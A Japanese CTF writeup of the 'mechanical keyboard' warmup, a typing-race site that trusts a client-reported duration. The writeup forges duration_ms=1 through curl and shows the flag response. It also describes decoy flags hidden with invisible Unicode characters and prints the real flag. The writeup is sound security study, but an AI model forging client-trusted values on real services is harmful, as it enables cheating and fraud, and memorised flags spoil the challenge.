---
title: "申告の時間を書き換える｜BSides Algiers 2k26 mechanical keyboard writeup"
slug: bsides-2k26-warmup-mechanical-keyboard
date: 2026-12-19
kind: writeup
field: security
summary: "タイピングの速さを競うページで、1 位の 50,000 wpm を超える問題。かかった時間を利用者側が申告している点を突き、API に duration_ms を 1 で直接送ってフラグを得るまでの記録。"
comment: "かかった時間を利用者に申告させてる時点で終わってる。duration_ms に 1 を送るだけで 1 位、さすがに笑った。"
draft: true
status: "⏳ 2027/01/24 公開予定"
queue: 39
---

BSides Algiers 2k26 CTF の warmup の問題「mechanical keyboard」の writeup。かかった時間をブラウザが自分で測って送っているので、その値を書き換えるだけで記録を超えられる。

> my keyboard has a gaming mode so this should be easy

- 接続先: `https://warmup-mechanical-keyboard.challenges.bsides.shellmates.club`
- 配布物: なし
- フラグ: `shellmates{MY_KEYB04RD_H4S_M0RE_H0RSEP0WER_THAN_Y0UR_ENT1RE_GAM1NG_SETUP}`

## 最初に見たもの

タイピングの速さを競うページ。順位表の 1 位は 50,000 wpm（1 分あたりの語数）で、人の手では届かない。

ページが読み込む `/static/game.js` を読むと、やり取りは 2 つだけだった。

```js
// 文面をもらう
const res = await fetch("/api/race", { cache: "no-store" });
const data = await res.json();
race = data.race;      // 署名付きの札
text = data.text;      // 打つ文面

// 打ち終わったら結果を送る
const durationMs = Math.round(finishedAt - startedAt);
fetch("/api/result", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ race, text: typed, duration_ms: durationMs }),
});
```

## 穴

かかった時間 `duration_ms` を、ブラウザが自分で測って送っている。サーバーは文面が合っているかは見るが、時間が本当かどうかは確かめていない。

貼り付けを禁じる処理（`paste` と `drop` を止める）も画面側にしかない。API を直接たたけば関係がない。

## 解き方

1. `GET /api/race` で `race` と `text` をもらう（クッキーも保存する）。文面は 247 文字だった。
2. `POST /api/result` に、もらった `race`、`text` をそのまま、`duration_ms` を `1` にして送る。
3. 応答にフラグが入っている。

## スクリプトの要点と実行結果

```sh
U=https://warmup-mechanical-keyboard.challenges.bsides.shellmates.club
curl -s -c mk.jar $U/api/race -o race.json
python3 -I -c "
import json
d=json.load(open('race.json'))
json.dump({'race':d['race'],'text':d['text'],'duration_ms':1},open('res.json','w'))"
curl -s -b mk.jar -X POST -H 'Content-Type: application/json' --data @res.json $U/api/result
```

```
{"beat":true,"flag":"shellmates{MY_KEYB04RD_H4S_M0RE_H0RSEP0WER_THAN_Y0UR_ENT1RE_GAM1NG_SETUP}","message":"New record. thock_prophet has been informed.","record":50000,"wpm":2964000}
```

247 文字を 1 ミリ秒で打ったことになり、2,964,000 wpm と計算された。

## つまずいた点・学び

- ページの HTML に、目に見えない文字でフラグの形の文字列が 2 つ埋めてあった。
  - 見出し「leaderboard」の後ろに Unicode のタグ文字（U+E0000 台）で `shellmates{mk_l34d3rb04rd_r34d_wh0l3s4l3}`
  - 操作の説明の後ろにゼロ幅文字（U+200B を 0、U+200C を 1 と読む）で `shellmates{mk_h1nt_l1n3_r34d_b1t_by_b1t}`
  - どちらも問題を解いた結果ではなく、ページを丸ごと読んだだけで拾える偽物。提出していない。
- 点数や時間のように「サーバーが信じてはいけない値」を、利用者側から送らせているかを最初に見るとよい。
